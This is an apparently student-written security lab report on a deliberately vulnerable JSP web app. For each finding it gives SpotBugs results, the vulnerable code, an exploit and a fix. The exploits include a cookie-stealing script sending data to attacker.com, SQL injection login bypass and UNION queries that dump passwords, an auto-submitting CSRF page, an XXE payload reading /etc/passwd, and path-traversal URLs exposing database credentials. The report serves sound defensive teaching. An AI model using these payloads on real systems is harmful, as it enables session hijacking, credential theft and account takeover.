## 1. XSS, SQLi, and Cookies

### 1.1 Forum jSP

For the forum using SpotBugs we detected 2 different vulnerabilities:
- XSS
- SQLi


### 1.1 Forum JSP

For the forum using SpotBugs we detected 2 different vulnerabilities:
- XSS
- SQLi

#### 1.1.1. Forum XSS

The same persistent/stored XSS vulnerability exists across three forum-related files — `forum.jsp`, `forumposts.jsp`, and `forumUsersList.jsp`. In all cases, data fetched from the database is printed directly into HTML with no escaping. The attack chain is connected: a payload injected once (via the forum post form or registration) fires on all three pages.

**Vulnerable code:**

`forum.jsp` — post list rendering:
```js
out.print("<td><a href='forumposts.jsp?postid=" + rs.getString("postid") + "'>"
    + rs.getString("title") + "</a></td>");

out.print("<a href='UserDetails.jsp?username=" + rs.getString("user") + "'>"
    + rs.getString("user") + "</a>");

// else branch also affected
out.print(rs.getString("user"));
```

`forumposts.jsp` — individual post view:
```js
out.print("<b style='font-size:22px'>Title:" + rs.getString("title") + "</b>"); 
out.print("<br/>-  Posted By " + rs.getString("user")); 
out.print("<br/><br/>Content:<br/>" + rs.getString("content"));
```

`forumUsersList.jsp` — users list:
```js
out.print("<a href='UserDetails.jsp?username=" + rs.getString("username") + "'>"
    + rs.getString("username") + "</a>");
```

![Forum XSS SpotBugs1](screenshots/xss/forum_spot1.png)
![Forum XSS SpotBugs2](screenshots/xss/forum_spot2.png)
![Forum XSS SpotBugs3](screenshots/xss/forum_spot3.png)

**Exploit:**

Post with this as the title in the forum form:

`<script>alert(1)</script>`

It gets stored in the DB and executes for every user that visits any of the three pages. That's persistent/stored XSS. A real attacker would use a payload like:

`<script>fetch('https://attacker.com/steal?c='+document.cookie)</script>`

Which silently sends the victim's session cookie to an external server, allowing session hijacking.

![Forum Simple Exploit](screenshots/xss/forum_simple_exploit.png)
![Forum Simple Exploit2](screenshots/xss/forum_simple_exploit2.png)

**Fix:**

Import at the top of each affected file:

`<%@page import="org.apache.commons.text.StringEscapeUtils"%>`

`forum.jsp`:
```js
String safeTitle    = StringEscapeUtils.escapeHtml4(rs.getString("title"));
String safePostId   = StringEscapeUtils.escapeHtml4(rs.getString("postid"));
String safeUsername = StringEscapeUtils.escapeHtml4(rs.getString("user"));

out.print("<td><a href='forumposts.jsp?postid=" + safePostId + "'>"
    + safeTitle + "</a></td>");
out.print("<a href='UserDetails.jsp?username=" + safeUsername + "'>"
    + safeUsername + "</a>");
// else branch
out.print(safeUsername);
```

`forumposts.jsp`:
```js
String safeTitle   = StringEscapeUtils.escapeHtml4(rs.getString("title"));
String safeUser    = StringEscapeUtils.escapeHtml4(rs.getString("user"));
String safeContent = StringEscapeUtils.escapeHtml4(rs.getString("content"));

out.print("<b style='font-size:22px'>Title:" + safeTitle + "</b>");
out.print("<br/>- Posted By " + safeUser);
out.print("<br/><br/>Content:<br/>" + safeContent);
```

`forumUsersList.jsp`:
```js
String safeUsername = StringEscapeUtils.escapeHtml4(rs.getString("username"));

out.print("<a href='UserDetails.jsp?username=" + safeUsername + "'>"
    + safeUsername + "</a>");
```

![Forum XSS Fix](screenshots/xss/forum_fix.png)

---

#### 1.1.2. Forum SQLi

The same SQLi vulnerability exists across two forum files — `forum.jsp` and `forumposts.jsp`.

**Vulnerable code:**

`forum.jsp` — INSERT statement:
```js
stmt.executeUpdate("INSERT into posts(content,title,user) values ('"
    + content + "','" + title + "','" + user + "')");
```

`forumposts.jsp` — SELECT statement:
```js
rs = stmt.executeQuery("select * from posts where postid=" + postid);
```

In both cases raw user input is concatenated directly into the SQL query.

![Forum SQLI](screenshots/sqli/forum_sqli1.png)

**Exploit for `forum.jsp`:**

Using this as the title field:

`test','hacker'), ('injected content','injected title','hacker2'); --`

Produces:

```sql
INSERT into posts(content,title,user) values ('as','test','hacker'), ('injected content','injected title','hacker2');
```

This inserts a completely fake post attributed to a non-existent user, entirely bypassing the session-based user assignment.

![Forum SQLI Simple Exploit](screenshots/sqli/forum_sqli_simple_exploit.png)

**Exploit for `forumposts.jsp`:**

https://localhost:8081/vulnerability/forumposts.jsp?postid=1 OR 1=1
https://localhost:8081/vulnerability/forumposts.jsp?postid=1 UNION SELECT null,username,password,null FROM users--

The second payload dumps usernames and passwords directly from the users table.

**Fix for `forum.jsp`:**

```js
if(con != null && !con.isClosed()) {
    // use session value directly, ignore the hidden field
    String safeUser = (session.getAttribute("user") != null) 
                        ? session.getAttribute("user").toString() 
                        : "Anonymous";
    
    PreparedStatement ps = con.prepareStatement(
        "INSERT INTO posts(content, title, user) VALUES (?, ?, ?)"
    );
    ps.setString(1, content);
    ps.setString(2, title);
    ps.setString(3, safeUser);
    ps.executeUpdate();
    out.print("Successfully posted");
}
```

**Fix for `forumposts.jsp`:**

Import at the top:

`<%@page import="java.sql.PreparedStatement"%>`

```js
PreparedStatement ps = con.prepareStatement("SELECT * FROM posts WHERE postid = ?");
ps.setInt(1, Integer.parseInt(postid));
ResultSet rs = ps.executeQuery();
```

![SpotBugs SQLI fix](screenshots/sqli/forum_sqli1_fix.png)

---

#### 1.1.3. Forum Cookies

No cookie vulnerabilities specific to the forum files were found. The cookie issues are contained in the login flow covered in section 1.2.3.


### 1.2 Login

#### 1.2.1. Login XSS

Two XSS vulnerabilities were found in `login.jsp`.

The first is in the cookie values being read and printed directly into the HTML form fields:

```java
out.print(username);
out.print(password);
```

![Login](screenshots/xss/login_spot1.png)


These values come from cookies (`username` and `password`) which are set client-side and can be freely modified by an attacker. If a malicious value is stored in those cookies, it gets rendered raw into the page HTML.

**Exploit:**

Using a browser or ZAP, set the `username` cookie to:

`<script>alert('XSS')</script>`

Then visit the login page — the script executes because the cookie value is printed directly into the `value` attribute of the input field without escaping.

![Login](screenshots/xss/login_simple_exploit1.png)


The second is the `err` parameter, printed raw from the URL query string:

```java
if(request.getParameter("err") != null){ out.print(request.getParameter("err")); }
```

![Login](screenshots/xss/login_spot2.png)


This is reflected XSS — an attacker can craft a malicious link:

`https://localhost:8081/login.jsp?err=<script>alert(1)</script>`

![Login](screenshots/xss/login_simple_exploit1.png)

Anyone who clicks it gets the script executed in their browser. Unlike the cookie XSS which requires the attacker to first modify the victim's cookies, this one only requires sending a link.

**Fix:**

Import at the top of `login.jsp`:

`<%@page import="org.apache.commons.text.StringEscapeUtils"%>`

```java
// cookie values
out.print(StringEscapeUtils.escapeHtml4(username));
out.print(StringEscapeUtils.escapeHtml4(password));

// err parameter
if(request.getParameter("err") != null){ 
    out.print(StringEscapeUtils.escapeHtml4(request.getParameter("err"))); 
}
```

---

#### 1.2.2. Login SQLi

Both `AdminLogin` and `LoginValidator` build SQL queries by concatenating raw user input.

**Vulnerable code in `AdminLogin`:**

```java
rs = stmt.executeQuery("select * from users where username='" + user 
    + "' and password='" + pass + "' and privilege='admin'");
```

**Vulnerable code in `LoginValidator`:**

```java
rs = stmt.executeQuery("select * from users where username='" + user
    + "' and password='" + pass + "'");
```

Both `user` and `pass` come directly from `request.getParameter()` with no sanitization.

![Login](screenshots/sqli/login_sqli1.png)



**Exploit:**

Classic authentication bypass. entering this as the username in the login form we can login into admin with a random passowrd:

`admin' OR 1=1 --`

Produces:

```sql
select * from users where username='admin' OR 1=1 --' and password='...'
```

The `OR 1=1` condition is always true and the `--` comments out the rest of the query including the password check, granting access to the admin account without knowing the password.

**Fix for `AdminLogin`:**

```java
PreparedStatement ps = con.prepareStatement(
    "SELECT * FROM users WHERE username = ? AND password = ? AND privilege = 'admin'"
);
ps.setString(1, user);
ps.setString(2, pass);
ResultSet rs = ps.executeQuery();
```

**Fix for `LoginValidator`:**

```java
PreparedStatement ps = con.prepareStatement(
    "SELECT * FROM users WHERE username = ? AND password = ?"
);
ps.setString(1, user);
ps.setString(2, pass);
ResultSet rs = ps.executeQuery();
```

Add the import to both files:

`<%@page import="java.sql.PreparedStatement"%>`

---

#### 1.2.3. Login Cookies

Both `AdminLogin` and `LoginValidator` create cookies without `HttpOnly` or `Secure` flags.

**Vulnerable code in `AdminLogin`:**

```java
Cookie privilege = new Cookie("privilege", "admin");
privilege.setPath(request.getContextPath());
response.addCookie(privilege);
```

**Vulnerable code in `LoginValidator`:**

```java
Cookie privilege = new Cookie("privilege", "user");
Cookie username = new Cookie("username", user);
Cookie password = new Cookie("password", pass);
```

![Login](screenshots/cookies/login_cookies.png)


Three problems:

1. **No `HttpOnly` flag** — cookies are accessible via `document.cookie` in JavaScript, meaning any XSS vulnerability can steal them directly
2. **No `Secure` flag** — cookies can be transmitted over plain HTTP, exposing them to network interception
3. **Password stored in a cookie in plaintext** — storing credentials in a cookie is itself a serious vulnerability regardless of flags

**Exploit:**

Combined with the XSS vulnerabilities found earlier, an attacker can steal the session using:

`<script>fetch('https://attacker.com/steal?c='+document.cookie)</script>`

This sends the `privilege`, `username`, and `password` cookies to the attacker's server because `HttpOnly` is not set.

**Fix:**

```java
Cookie privilege = new Cookie("privilege", "user");
privilege.setHttpOnly(true); // blocks JS access
privilege.setSecure(true);   // HTTPS only

Cookie username = new Cookie("username", user);
username.setHttpOnly(true);
username.setSecure(true);

// remove the password cookie entirely — never store credentials in cookies
```

For `AdminLogin`:

```java
Cookie privilege = new Cookie("privilege", "admin");
privilege.setPath(request.getContextPath());
privilege.setHttpOnly(true);
privilege.setSecure(true);
response.addCookie(privilege);
```

![Login](screenshots/cookies/login_full_fix.png)


### 1.3 Password Recovery

#### 1.3.1. Password Recovery XSS

The only real XSS vulnerability in the password recovery flow is in `forgotpassword.jsp`, where the username and password are fetched from the DB and printed raw:

```java
out.print("Hello " + rs.getString("username") + ", <b class='success'> Your Password is: " + rs.getString("password"));
```

If a malicious username was stored in the DB (e.g. via a crafted registration), it would execute here when the password recovery page renders it.


![ForgotPassword](screenshots/xss/forgot_password_spot1.png)


**Exploit:**

Register an account with this as the username:

`<script>alert('XSS')</script>`

Then trigger the password recovery for that account. The script executes when the page renders the username from the DB.

**Fix:**

Import at the top of `forgotpassword.jsp`:

`<%@page import="org.apache.commons.text.StringEscapeUtils"%>`

```java
out.print("Hello " + StringEscapeUtils.escapeHtml4(rs.getString("username")) 
    + ", <b class='success'> Your Password is: " 
    + StringEscapeUtils.escapeHtml4(rs.getString("password")));
```

---

#### 1.3.2. Password Recovery SQLi

Two SQL injection vulnerabilities exist in the password recovery flow.

**Vulnerable code in `forgotpassword.jsp`:**

```java
rs = stmt.executeQuery("select * from users where username='"
    + request.getParameter("username").trim()
    + "' and secret='" + request.getParameter("secret") + "'");
```

Both `username` and `secret` come directly from POST parameters with no sanitization.

![ForgotPassword](screenshots/sqli/forgotpassword_sqli1.png)

**Vulnerable code in `changepassword.jsp`:**

```java
stmt.executeUpdate("Update users set password='" + pass + "' where id=" + id);
```

`pass` comes from `request.getParameter("password")` and is concatenated directly. `id` comes from the session so it is not injectable, but `pass` is enough.

![ForgotPassword](screenshots/sqli/changepassword_sqli1.png)

**Exploit for `forgotpassword.jsp`:**

Enter this in the recovery form:

username: admin
secret: ' OR '1'='1

This returns the admin password

**Exploit for `changepassword.jsp`:**

Enter this as the new password:

`anything' WHERE id=1; --`

Produces:

```sql
Update users set password='anything' WHERE id=1; --' where id=...
```

This updates the admin's password instead of the logged-in user's.

**Fix for `forgotpassword.jsp`:**

```java
PreparedStatement ps = con.prepareStatement(
    "SELECT * FROM users WHERE username = ? AND secret = ?"
);
ps.setString(1, request.getParameter("username").trim());
ps.setString(2, request.getParameter("secret"));
ResultSet rs = ps.executeQuery();
```

**Fix for `changepassword.jsp`:**

```java
PreparedStatement ps = con.prepareStatement(
    "UPDATE users SET password = ? WHERE id = ?"
);
ps.setString(1, pass);
ps.setInt(2, Integer.parseInt(id));
ps.executeUpdate();
```

Add the import to both files:

`<%@page import="java.sql.PreparedStatement"%>`

---

#### 1.3.3. Password Recovery Cookies



### 1.4 Change Info

#### 1.4.1. Change Info XSS

The `info` parameter from the request is used only in a SQL statement and never printed back to the page, so there is no reflected XSS vector here.

---

#### 1.4.2. Change Info SQLi

Two SQL injection vulnerabilities exist in `changeinfo.jsp`, both updating user fields with raw request parameters.

**Vulnerable code:**

```java
String info = request.getParameter("info");
String id = session.getAttribute("userid").toString();

stmt.executeUpdate("Update users set about='" + info + "' where id=" + id);
```

```java
stmt.executeUpdate("Update users set email='" + email + "' where id=" + id);
```

`info` and `email` come directly from `request.getParameter()`. `id` comes from the session so it is not injectable, but the other two parameters are enough.

![ChangeInfo](screenshots/sqli/changeinfo_sqli1.png)

**Exploit:**

Enter this as the info field:

`anything' WHERE id=1; --`

Produces:

```sql
Update users set about='anything' WHERE id=1; --' where id=...
```

This overwrites the admin's `about` field instead of the logged-in user's, by hijacking the WHERE clause.

**Fix:**

```java
PreparedStatement ps = con.prepareStatement(
    "UPDATE users SET about = ? WHERE id = ?"
);
ps.setString(1, info);
ps.setInt(2, Integer.parseInt(id));
ps.executeUpdate();
```

```java
PreparedStatement ps = con.prepareStatement(
    "UPDATE users SET email = ? WHERE id = ?"
);
ps.setString(1, email);
ps.setInt(2, Integer.parseInt(id));
ps.executeUpdate();
```

Add the import at the top of `changeinfo.jsp`:

`<%@page import="java.sql.PreparedStatement"%>`

---

#### 1.4.3. Change Info Cookies




## 2. CSRF

### 2.1 Change Password

#### Attack

CSRF works because browsers automatically attach cookies to every request, regardless of where the request originated. Since `changepassword.jsp` only checks that the user is logged in via session, any page can trigger it on the victim's behalf.

An attacker hosts this malicious page:

```html
<html>
  <body>
    <form id="csrf" action="https://localhost:8081/changepassword.jsp" method="POST">
      <input type="hidden" name="password" value="hacked"/>
      <input type="hidden" name="confirmpassword" value="hacked"/>
      <input type="hidden" name="change" value="Change"/>
    </form>
    <script>document.getElementById('csrf').submit();</script>
  </body>
</html>
```

If a logged-in victim visits this page, the form auto-submits silently. The browser includes the victim's session cookies automatically and the server processes it as a legitimate password change.

![ForgotPassowrdCSFR](screenshots/csfr/forgotpassword_csfr.png)


#### Fix — Synchronization Token

The synchronization token scheme works as follows:
1. When the form page loads, the server generates a random token and stores it in the session
2. The token is embedded as a hidden field in the form
3. On POST, the server checks the submitted token matches the one in the session
4. An attacker's page cannot know the token, so forged requests are rejected

Generate and store the token when the page loads:

```jsp
if(session.getAttribute("csrfToken") == null) {
    String token = java.util.UUID.randomUUID().toString();
    session.setAttribute("csrfToken", token);
}
String csrfToken = session.getAttribute("csrfToken").toString();
```

Add the hidden field inside the form:

```html
<input type="hidden" name="csrfToken" value="<%= csrfToken %>"/>
```

Validate before processing the POST:

```jsp
String submittedToken = request.getParameter("csrfToken");
if(submittedToken == null || !submittedToken.equals(csrfToken)) {
    out.print("<b class='fail'>Invalid request - CSRF token mismatch</b>");
} else {
    // process password change normally
    // regenerate token after successful use
    session.setAttribute("csrfToken", java.util.UUID.randomUUID().toString());
}
```
![ChangePasswordFulLFix](screenshots/csfr/change_password_full_fix.png)


---

### 2.2 Change Info

NAO CONSEGUI TIRAR PRINTS PQ ZAP TA MORTO

#### Attack

`change-info.jsp` uses `method="GET"`, making the attack even simpler — no form needed. A single image tag is enough:

```html
<img src="https://localhost:8081/change-info.jsp?info=hacked&change=Change"/>
```

The victim's browser loads this "image", which triggers the GET request with session cookies attached, silently updating their info.

ZAP confirms the vulnerability through a passive scan alert on `change-info.jsp`:

> **Cookie Without SameSite Attribute** — `https://localhost:8081/vulnerability/csrf/change-info.jsp`

The absence of the `SameSite` attribute on cookies means the browser will attach them to cross-origin requests, which is exactly what a CSRF attack relies on.

#### Fix - Synchronization Token + Switch to POST

State-changing operations should never use GET, so the form method must be changed first. Then the same token scheme is applied.

Change the form method:

```html
<form action="change-info.jsp" method="POST">
```

Generate and store the token when the page loads:

```jsp
if(session.getAttribute("csrfToken") == null) {
    String token = java.util.UUID.randomUUID().toString();
    session.setAttribute("csrfToken", token);
}
String csrfToken = session.getAttribute("csrfToken").toString();
```

Add the hidden field inside the form:

```html
<input type="hidden" name="csrfToken" value="<%= csrfToken %>"/>
```

Validate before processing:

```jsp
String submittedToken = request.getParameter("csrfToken");
if(submittedToken == null || !submittedToken.equals(csrfToken)) {
    out.print("<b class='fail'>Invalid request - CSRF token mismatch</b>");
} else {
    // process info change normally
    session.setAttribute("csrfToken", java.util.UUID.randomUUID().toString());
}
```

![ChangeInfoFullFix](screenshots/csfr/change_info_full_fix.png)


## 3. Other Vulnerabilities

Each vulnerability was identified via SpotBugs (FindSecBugs) and confirmed through penetration testing. All three are distinct from XSS, SQLi, CSRF, and Cookie issues.

---

### 3.1 XXE - XML External Entity Injection

**File:** `xxe.java` (line 53) | **Endpoint:** POST `/xxe.do`

XXE (XML External Entity) is a vulnerability that occurs when an XML parser processes external entity references defined in a DTD (Document Type Definition) within the XML input. An attacker can craft malicious XML that instructs the parser to read local files from the server, perform server-side requests to internal services, or even cause denial of service. It is listed as part of OWASP Top 10 (A05:2021 - Security Misconfiguration).

#### 3.1.1. Static Analysis (SpotBugs)

SpotBugs flagged `XXE_DOCUMENT` on `xxe.java:53` - the use of `DocumentBuilder.parse()` without disabling external entities.

![SpotBugs XXE finding](screenshots/xxe/spotbugs.png)

#### 3.1.2. Vulnerable Code

```java
DocumentBuilderFactory factory = DocumentBuilderFactory.newInstance();
DocumentBuilder builder = factory.newDocumentBuilder();
InputSource is = new InputSource(xml);
Document doc = builder.parse(is);
```

The `DocumentBuilderFactory` is created with default settings, which allow DTDs and external entities. The XML input comes directly from the HTTP request body (`request.getInputStream()`) with no sanitization. This means any user can send crafted XML with a `<!DOCTYPE>` declaration containing external entity references, and the server will resolve them.

#### 3.1.3. Exploit

<!-- Screenshot: XXE page before attack -->
![XXE page](screenshots/xxe/page_before.png)

The application provides an XXE demo page at `/vulnerability/Injection/xxe.jsp` with a "Send Request" button that sends a sample XML to the `/xxe.do` endpoint. We intercepted this request and replaced the XML body with a malicious payload containing an external entity that reads `/etc/passwd` from the server's filesystem:

<!-- Screenshot: exploit result showing /etc/passwd -->
![XXE exploit result](screenshots/xxe/exploit_result.png)

Payload used (via browser console on the XXE page):
```javascript
fetch('/xxe.do', {
  method: 'POST',
  body: '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><users><username>&xxe;</username><email>test@test.com</email></users>'
}).then(r => r.text()).then(t => document.getElementById('result').innerHTML = t)
```

The `<!DOCTYPE>` declaration defines an external entity `xxe` that points to `file:///etc/passwd`. When the parser encounters `&xxe;` in the XML body, it replaces it with the contents of that file. The server then returns the parsed result, exposing the full contents of `/etc/passwd` to the attacker. In a real scenario, an attacker could use this to read application configuration files, source code, or any file accessible to the server process.

#### 3.1.4. Fix

```java
DocumentBuilderFactory factory = DocumentBuilderFactory.newInstance();
factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
factory.setFeature("http://xml.org/sax/features/external-general-entities", false);
factory.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
DocumentBuilder builder = factory.newDocumentBuilder();
```

The fix disables DTD processing entirely via `disallow-doctype-decl`, which prevents the parser from accepting any `<!DOCTYPE>` declarations. As an additional layer of defense, we also disable external general and parameter entities explicitly. With these features set, any XML containing a DTD will be rejected immediately with a parsing error, making XXE exploitation impossible.

<!-- Screenshot: exploit blocked after fix -->
![XXE fix verification](screenshots/xxe/fix_blocked.png)

<!-- Screenshot: SpotBugs after fix -->
![SpotBugs after fix](screenshots/xxe/spotbugs_after_fix.png)

---

### 3.2 XPath Injection

**File:** `XPathQuery.java` (lines 51-55) | **Endpoint:** POST `/XPathQuery.do`

XPath Injection is an attack technique similar to SQL Injection, but targeting XPath queries used to navigate XML documents. When user input is concatenated directly into an XPath expression, an attacker can manipulate the query logic to bypass authentication, extract data, or enumerate the XML structure. Unlike SQL Injection which targets databases, XPath Injection targets XML data stores.

#### 3.2.1. Static Analysis (SpotBugs)

SpotBugs flagged `XPATH_INJECTION` on `XPathQuery.java:55` - user input concatenated directly into an XPath expression.

![SpotBugs XPath finding](screenshots/xpath/spotbugs.png)

#### 3.2.2. Vulnerable Code

```java
String user = request.getParameter("username");
String pass = request.getParameter("password");

String xPression = "/users/user[username='" + user + "' and password='"
    + pass + "']/name";
String name = xPath.compile(xPression).evaluate(xDoc);
```

The `username` and `password` parameters come directly from the HTTP request and are concatenated into the XPath expression using string concatenation. This is the XPath equivalent of SQL Injection: the query is built dynamically with untrusted input, allowing an attacker to inject XPath operators and modify the query logic. The XML document being queried (`WEB-INF/users.xml`) contains usernames, passwords, and emails in plaintext.

#### 3.2.3. Exploit

<!-- Screenshot: XPath login page before attack -->
![XPath login page](screenshots/xpath/page_before.png)

The application provides an XPath-based login form at `/vulnerability/Injection/xpath_login.jsp`. We entered `' or '1'='1` as both username and password:

<!-- Screenshot: successful bypass showing "Hello NEO" -->
![XPath injection bypass](screenshots/xpath/exploit_result.png)

This transforms the intended query:
```xpath
/users/user[username='admin' and password='secret']/name
```
Into:
```xpath
/users/user[username='' or '1'='1' and password='' or '1'='1']/name
```

The injected `or '1'='1'` conditions are always true, so the query matches every `<user>` element in the XML document. The `evaluate()` method returns the first match, which is user "NEO", effectively bypassing authentication without knowing any valid credentials.

#### 3.2.4. Fix

```java
final String userInput = user;
final String passInput = pass;
xPath.setXPathVariableResolver(new javax.xml.xpath.XPathVariableResolver() {
    @Override
    public Object resolveVariable(javax.xml.namespace.QName variableName) {
        if ("username".equals(variableName.getLocalPart())) return userInput;
        if ("password".equals(variableName.getLocalPart())) return passInput;
        return null;
    }
});

String xPression = "/users/user[username=$username and password=$password]/name";
String name = xPath.compile(xPression).evaluate(xDoc);
```

The fix uses `XPathVariableResolver` to parameterize the query, which is the XPath equivalent of prepared statements in SQL. Instead of concatenating user input into the expression string, we use variables (`$username`, `$password`) that are resolved at evaluation time by the custom resolver. This way, the user input is always treated as a literal string value, never as part of the XPath syntax, making injection impossible regardless of what characters the input contains.

<!-- Screenshot: exploit blocked after fix -->
![XPath fix verification](screenshots/xpath/fix_blocked.png)

<!-- Screenshot: SpotBugs clean after fix -->
![SpotBugs clean](screenshots/xpath/spotbugs_after_fix.png)

---

### 3.3 Path Traversal / Unvalidated Forward

**File:** `ForwardMe.java` (lines 43-48) | **Endpoint:** GET `/ForwardMe?location=...`

Path Traversal via Unvalidated Forward occurs when a server-side forward mechanism (like Java's `RequestDispatcher`) accepts a user-controlled path without validation. Unlike an open redirect (which sends the user's browser to a different URL), a server-side forward happens internally within the application server. This is more dangerous because it can access resources that are normally protected from direct browser access, such as files under `WEB-INF/`, which contain configuration, source code, and credentials. This is classified under OWASP Top 10 as A01:2021 - Broken Access Control.

#### 3.3.1. Static Analysis (SpotBugs)

SpotBugs flagged `REQUESTDISPATCHER_FILE_DISCLOSURE` and `PATH_TRAVERSAL_IN` on `ForwardMe.java` - unvalidated user input passed to `RequestDispatcher.forward()`.

![SpotBugs Path Traversal finding](screenshots/path_traversal/spotbugs.png)

#### 3.3.2. Vulnerable Code

```java
String location = request.getParameter("location");
RequestDispatcher dispatcher = getServletContext()
    .getRequestDispatcher(location);
dispatcher.forward(request, response);
```

The `location` parameter comes directly from the HTTP request with no validation whatsoever. The `getRequestDispatcher()` method can resolve any path within the application context, including protected directories like `WEB-INF/`. Since this is a server-side forward (not a client redirect), the servlet container serves the file's content directly to the user, bypassing the security restrictions that normally prevent browsers from accessing `WEB-INF/` resources.

#### 3.3.3. Exploit

The application provides a page at `/vulnerability/unvalidated/OpenForward.jsp` with legitimate forward links to the home page, login, and forum:

<!-- Screenshot: OpenForward page -->
![Forward page](screenshots/path_traversal/page_before.png)

By manipulating the `location` parameter, an attacker can access any internal resource:

**1) Exposing servlet configuration:**
```
https://localhost:8081/ForwardMe?location=/WEB-INF/web.xml
```
![web.xml exposed](screenshots/path_traversal/exploit_result.png)

This reveals all servlet mappings, controller class names, and URL patterns, giving the attacker a complete map of the application's attack surface.

**2) Exposing database credentials:**
```
https://localhost:8081/ForwardMe?location=/WEB-INF/config.properties
```
![config.properties exposed](screenshots/path_traversal/exploit_result_2.png)

This exposes the database connection string, username, and password. With these credentials, an attacker could connect directly to the database, bypassing the application entirely, and read, modify, or delete any data.

#### 3.3.4. Fix

```java
String location = request.getParameter("location");
java.util.Set<String> allowed = new java.util.HashSet<>(java.util.Arrays.asList(
    "/index.jsp", "/login.jsp", "/vulnerability/forum.jsp"
));
if (location != null && allowed.contains(location)) {
    RequestDispatcher dispatcher = getServletContext()
        .getRequestDispatcher(location);
    dispatcher.forward(request, response);
} else {
    out.print("Invalid forward location");
}
```

The fix implements a whitelist approach: only a predefined set of known-safe destinations are allowed. Any `location` value not in the whitelist is rejected with an error message. A whitelist is preferred over a blacklist (e.g., blocking paths containing "WEB-INF") because blacklists can often be bypassed with encoding tricks or alternative path representations (e.g., URL encoding, double dots). With a whitelist, only explicitly approved paths are forwarded, eliminating the vulnerability entirely.

<!-- Screenshot: exploit blocked after fix -->
![Path Traversal fix verification](screenshots/path_traversal/fix_blocked.png)

Note: SpotBugs continues to flag this after the fix because it detects the `getRequestDispatcher(location)` pattern where `location` originates from user input, without understanding the whitelist validation. The exploit screenshot above confirms the vulnerability is effectively mitigated.

<!-- Screenshot: SpotBugs after fix -->
![SpotBugs after fix](screenshots/path_traversal/spotbugs_after_fix.png)

---

## References